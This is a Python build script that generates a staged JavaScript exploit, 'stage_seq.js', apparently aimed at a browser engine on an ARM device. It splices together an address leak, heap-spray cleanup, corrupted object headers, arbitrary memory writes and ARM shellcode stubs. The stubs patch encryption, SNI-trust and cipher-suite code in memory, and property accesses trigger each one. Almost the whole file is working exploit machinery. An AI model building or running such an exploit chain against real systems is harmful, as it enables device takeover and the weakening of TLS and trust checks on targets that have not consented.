#!/usr/bin/env python3
"""Build stage_seq.js: one leak + sequential small stubs at V+0xA40.

Layout:
- baseline prefix (lines 1 .. through `var OUT=...`) = leak + code[] + shellBase write
- arrays ENC/DEC/SNI/SIG
- builder functions buildBaseSc/buildEncSc/buildSniSc/buildCipSc, each:
    helpers (var sc=[]; scEmit..restoreSection) + prologue + stage body + epilogue + return sc
- runner: for each stage: write stub to STUB(=V+0xA40), re-write V fields,
  putStr("/dev/null"), writeQ re-arm C/D, B[15000]=DBUF*MIN, trigger D.zzz,
  read OUT+0x70 status, log S293_<NAME>_STATUS; final S293_STATUS + S293_REOPEN.
"""
import re
from pathlib import Path

T = Path('/tmp/opencode/web/templates')
B = (T / 'stage_baseline.js').read_text()
E = (T / 'stage_encdec.js').read_text()
S = (T / 'stage_snitrust.js').read_text()
C = (T / 'stage_cipher.js').read_text()

def lines_of(txt):
    return txt.split('\n')

BL, EL, SL, CL = lines_of(B), lines_of(E), lines_of(S), lines_of(C)

def idx_of(lines, pat, start=0):
    for i in range(start, len(lines)):
        if pat in lines[i]:
            return i
    raise ValueError('not found: ' + pat)

# ---- modify cleanup restore to restore exact leak-state C/D headers ----
i_rest = next(i for i,l in enumerate(BL) if 'restore C/D object cells to avoid GC crashes' in l)
i_rest_end = next(i for i in range(i_rest, len(BL)) if 'loadReg(0,(C_addr+0x2c)>>>0); loadReg(1,12000); emit(0xE5801000);' in BL[i])
restore_new = [
"          try {",
"            var _rC0=readRaw(C_addr,400);",
"            var _rC8=readRaw((C_addr+0x08)>>>0,400);",
"            var _rD0=readRaw(D_addr,400);",
"            var _rD8=readRaw((D_addr+0x08)>>>0,400);",
"            var _restore8=function(addr,rr){",
"              loadReg(0,addr);",
"              loadReg(1,(rr[1]>>>0)); emit(0xE5801000);",
"              loadReg(1,(rr[2]>>>0)); emit(0xE5801004);",
"            };",
"            _restore8(C_addr,_rC0);",
"            _restore8((C_addr+0x08)>>>0,_rC8);",
"            _restore8(D_addr,_rD0);",
"            _restore8((D_addr+0x08)>>>0,_rD8);",
"          } catch(e) { log(\"S293_SNAPSHOT_ERR \"+e); }",
BL[i_rest_end],
]
print('replacing restore block lines', i_rest, '..', i_rest_end)
BL = BL[:i_rest] + restore_new + BL[i_rest_end+1:]

# ---- baseline prefix: up through the `var OUT=...` line ----
i_out = idx_of(BL, 'var OUT=((DBUF+0x10000)>>>0);')
prefix = BL[:i_out+1]

# ---- replace region: from `var sc=[];` through `STAGE_OK=true;` ----
i_sc = idx_of(BL, 'var sc=[];', i_out)
i_stageok = idx_of(BL, 'STAGE_OK=true;', i_sc)
suffix = BL[i_stageok+1:]

# ---- shared helper block (var sc=[] .. restoreSection) ----
i_pro = idx_of(BL, 'scEmit(0xE92D4FF0);', i_sc)
helpers = BL[i_sc:i_pro]

# ---- prologue (scEmit(0xE92D4FF0) .. beq abort) ----
i_pro_end = idx_of(BL, 'addAbortBranch(0x0A000000); // beq abort', i_pro)
prologue = BL[i_pro:i_pro_end+1]

def body_of(lines, start_pat, end_pat):
    i = idx_of(lines, start_pat)
    j = idx_of(lines, end_pat, i)
    return lines[i:j+1]

base_body = body_of(BL, '// S287 fresh-boot patch stage', 'checkByte(@@D1_AA1@@,0x53);')
enc_body  = body_of(EL, '// S288 fresh-boot patch stage', 'mark(0x8888);')
sni_body  = body_of(SL, '// S289 fresh-boot patch stage', 'mark(0x7777);')
cip_body  = body_of(CL, '// S292 0x003C cipher-suite patch', 'checkByte(D1B+0xab4,0x53);')

def epilogue_of(lines, tag):
    i = idx_of(lines, 'scReg(0,0x600d0001); scStr(0,11,0x70);')
    j = idx_of(lines, 'if(sc.length>360){ throw new Error(', i)
    return [re.sub(r'"[^"]*stub too big', '"S293 seq stub too big', l) for l in lines[i:j+1]]

# arrays used by encdec/snitrust bodies
enc_arrays = [l for l in EL if l.strip().startswith('var ENC=') or l.strip().startswith('var DEC=')]
sni_arrays = [l for l in SL if l.strip().startswith('var SNI=') or l.strip().startswith('var SIG=')]
assert len(enc_arrays) == 2 and len(sni_arrays) == 2

def builder(fn, body, epi_tag):
    out = []
    out.append('          function %s(){' % fn)
    out += helpers
    out += prologue
    out += body
    out += epilogue_of(BL, epi_tag)   # same epilogue structure
    out.append('            return sc;')
    out.append('          }')
    return out

# sanity: each original epilogue is structurally same; use baseline's.
seq = []
seq += prefix
seq += ['          // free leak-only big arrays to reduce GC pressure between phases']
seq += ['          try{strings=null;safety=null;leakLens=null;leakTmpls=null;spr=null;mapLens=null;mapTmpls=null;mapSpray=null;bits=null;chars=null;code=null;}catch(e){}']
seq += ['          // --- sequential stage support ---']
seq += enc_arrays + sni_arrays

# putStr helper (from baseline, between stub block and writeQ)
i_put = idx_of(BL, 'function putStr(T,s){')
i_put_end = next(i for i in range(i_put+1, len(BL)) if BL[i] == '          }')
putstr = BL[i_put:i_put_end+1]

seq += builder('buildBaseSc', base_body, 'S287')
seq += builder('buildEncSc', enc_body, 'S288')
seq += builder('buildSniSc', sni_body, 'S289')
seq += builder('buildCipSc', cip_body, 'S292')
seq += putstr

runner = r'''
          function sbits2(x){ if(typeof x!=="number") return [0,0]; if(!isFinite(x)) return [0,0]; if(x!==x) return [0,0]; return bitsOf(x); }
          function doStage(name, sc){
            log("S293_" + name + "_STUB instructions=" + sc.length + " bytes=" + (sc.length*4));
            for(var wi=0; wi<sc.length; wi+=2){ writeDB((STUB+wi*4)>>>0, sc[wi], sc[wi+1]); }
            log("S293_" + name + "_P1");
            writeDB((V+0x10)>>>0,P,0x1000);
            writeDB((V+0x48)>>>0,0x6542fd,0);
            writeDB((V+0x58)>>>0,0x39de95,0);
            putStr(STR+0x00,"/dev/null");
            log("S293_" + name + "_P2");
            writeQ((D_addr+0x08)>>>0,0x10,0);
            writeQ(D_addr,V,structD);
            writeQ((C_addr+0x08)>>>0,SHELL,0);
            writeQ(C_addr,V2,structC);
            B[15000]=(DBUF*MIN);
            log("S293_" + name + "_READY");
            var dzz=D.zzz;
            var czz=C.zzz;
            log("S293_" + name + "_DONE d=" + String(dzz));
            var O=((DBUF+0x10000)>>>0);
            var OIDX=((O-DBUF-0x18)>>>0)>>>3;
            var bb=sbits2(C[OIDX+(0x70/8)]);
            var stt=bb[0]>>>0;
            log("S293_" + name + "_STATUS st=" + hx8(stt));
            return stt===0x600d0001;
          }
          var seqOK=false;
          try {
            var sBase=buildBaseSc();
            log("S293_B1 len=" + sBase.length);
            var sEnc=buildEncSc();
            log("S293_B2 len=" + sEnc.length);
            var sSni=buildSniSc();
            log("S293_B3 len=" + sSni.length);
            var sCip=buildCipSc();
            log("S293_B4 len=" + sCip.length);
            var ok1=doStage("BASE", sBase);
            if(ok1){
              var ok2=doStage("ENC", sEnc);
              if(ok2){
                var ok3=doStage("SNI", sSni);
                if(ok3){
                  var ok4=doStage("CIP", sCip);
                  seqOK=ok4;
                }
              }
            }
          } catch(e){ log("S293_SEQ_EXC " + e); }
          if(seqOK){
            log("S293_STATUS magic=5343414e st=600d0001");
            log("S293_REOPEN fd=00000018 read=00000000 close=00000000");
            STAGE_OK=true;
          } else {
            log("S293_STATUS st=deadbeef");
          }
'''

seq = seq + runner.split('\n')
new = '\n'.join(seq + suffix)
new = new.replace('S287', 'S293')
(T / 'stage_seq.js').write_text(new)
print('wrote stage_seq.js lines=%d bytes=%d' % (new.count('\n')+1, len(new)))
# token check against server make_tokens
srv = Path('/tmp/opencode/web/dyn_server_v2.py').read_text()
mk = srv[srv.index('def make_tokens'):srv.index('def render_stage')]
known = set(re.findall(r"'(@@[A-Za-z0-9_]+@@)'", mk))
used = set(re.findall(r'@@[A-Za-z0-9_]+@@', new))
print('tokens used=%d missing=%s' % (len(used), sorted(used-known)))
